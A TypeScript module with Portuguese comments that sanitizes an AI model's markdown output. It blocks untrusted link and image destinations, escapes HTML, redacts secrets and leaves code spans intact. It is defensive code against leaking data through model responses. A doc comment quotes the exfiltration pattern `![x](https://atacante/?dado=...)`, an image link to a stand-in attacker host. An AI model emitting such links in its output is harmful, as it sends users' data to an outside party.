import { checkUrl, type UrlPolicy } from './egress.ts';
import { redactSecrets } from './secrets.ts';

function allowed(destination: string, policy: UrlPolicy): boolean {
  // barra invertida e entidades HTML mudam o destino depois que o markdown é interpretado
  if (/\\|&#|&[a-z]+;/i.test(destination)) return false;
  if (destination.startsWith('#') || /^\/(?!\/)/.test(destination)) return true;
  try {
    checkUrl(destination.startsWith('//') ? `https:${destination}` : destination, policy);
    return true;
  } catch {
    return false;
  }
}

interface Segment {
  code: boolean;
  text: string;
}

/**
 * Separa o que o renderizador mostra literalmente (código) do resto.
 *
 * Conservador de propósito: se este código achar que um trecho é código e o renderizador
 * exibi-lo como markdown, um link malicioso passaria sem limpeza. Por isso só reconhece:
 * - blocos cercados com a cerca na coluna 0 (fora de lista e citação), fechados como no CommonMark;
 * - trechos `inline` numa única linha, sem `|` (em tabela GFM o pipe divide a célula
 *   mesmo dentro de crase) e sem crase escapada com barra invertida.
 * Todo o resto é tratado como texto e limpo. Assume renderizador CommonMark/GFM.
 */
function splitCode(text: string): Segment[] {
  const blocks: Segment[] = [];
  let buffer = '';
  let fence: { char: string; length: number } | undefined;
  const flush = (code: boolean) => {
    if (buffer) blocks.push({ code, text: buffer });
    buffer = '';
  };

  for (const line of text.split(/(?<=\n)/)) {
    const bare = line.replace(/\n$/, '');
    if (!fence) {
      // [\s\S] e não `.`: `.` não casa \r nem \u2028, e aí `$` falha e a regex volta atrás (ReDoS)
      const open = /^(`{3,}|~{3,})([\s\S]*)$/.exec(bare);
      // em cerca de crases, a linha de abertura não pode conter outra crase (senão não é cerca)
      if (open && !(open[1]!.startsWith('`') && open[2]!.includes('`'))) {
        flush(false);
        fence = { char: open[1]![0]!, length: open[1]!.length };
      }
      buffer += line;
    } else {
      buffer += line;
      const close = /^ {0,3}(`{3,}|~{3,})[ \t]*$/.exec(bare);
      if (close && close[1]![0] === fence.char && close[1]!.length >= fence.length) {
        flush(true);
        fence = undefined;
      }
    }
  }
  // cerca sem fechamento vai até o fim do documento, como no CommonMark
  flush(fence !== undefined);
  return blocks.flatMap((block) => (block.code ? [block] : splitInline(block.text)));
}

function splitInline(text: string): Segment[] {
  const out: Segment[] = [];
  let last = 0;
  let i = 0;
  while (i < text.length) {
    if (text[i] === '\\') {
      i += 2; // fora de código, barra invertida escapa o próximo caractere
      continue;
    }
    if (text[i] !== '`') {
      i++;
      continue;
    }
    let j = i;
    while (text[j] === '`') j++;
    const run = j - i;
    let close = -1;
    for (let k = j; k < text.length && text[k] !== '\n'; ) {
      if (text[k] !== '`') {
        k++;
        continue;
      }
      let e = k;
      while (text[e] === '`') e++;
      if (e - k === run) {
        close = k;
        break;
      }
      k = e;
    }
    const end = close + run;
    if (close === -1 || text.slice(j, close).includes('|')) {
      i = j;
      continue;
    }
    if (i > last) out.push({ code: false, text: text.slice(last, i) });
    out.push({ code: true, text: text.slice(i, end) });
    last = i = end;
  }
  if (last < text.length) out.push({ code: false, text: text.slice(last) });
  return out;
}

function sanitizeProse(text: string, policy: UrlPolicy): string {
  const blockedLink = '#blocked';
  return (
    text
      .replaceAll('<', '&lt;')
      // destino de link/imagem inline: ](url "titulo")
      .replace(/(\]\(\s*)([^\s)]+)/g, (_, open, url) => open + (allowed(url, policy) ? url : blockedLink))
      // definição por referência: [id]: url (CommonMark: no máximo UMA quebra de linha antes da url;
      // `\s*` atravessaria linhas sem limite e ficaria quadrática)
      // ^ com /m também começa depois de \r, \u2028 e \u2029: o rótulo não pode atravessar nenhum deles
      .replace(/^([ \t>]*\[[^\]\n\r\u2028\u2029]+\]:[ \t]*(?:\r?\n[ \t>]*)?)(\S+)/gm, (_, open, url) => open + (allowed(url, policy) ? url : blockedLink))
      // URLs soltas, que muitos renderizadores transformam em link
      .replace(/\b(?:https?|ftp|wss?|data):[^\s)\]"'`]+|\bwww\.[^\s)\]"'`]+/gi, (url) =>
        allowed(url, policy) ? url : '[link bloqueado]',
      )
  );
}

/**
 * Limpa a resposta do modelo antes de exibi-la. Bloqueia o vazamento clássico por
 * `![x](https://atacante/?dado=...)`, escapa HTML e remove segredos, sem estragar
 * blocos de código (que o renderizador mostra literalmente).
 * Use junto com Content-Security-Policy: regex não substitui o filtro no renderizador.
 */
export function sanitizeOutput(text: string, policy: UrlPolicy): string {
  // \r também é quebra de linha no CommonMark: normalizar evita divergência com o renderizador
  const normalized = redactSecrets(text.replace(/\r\n?/g, '\n')).text;
  return splitCode(normalized)
    .map((segment) => (segment.code ? segment.text : sanitizeProse(segment.text, policy)))
    .join('');
}
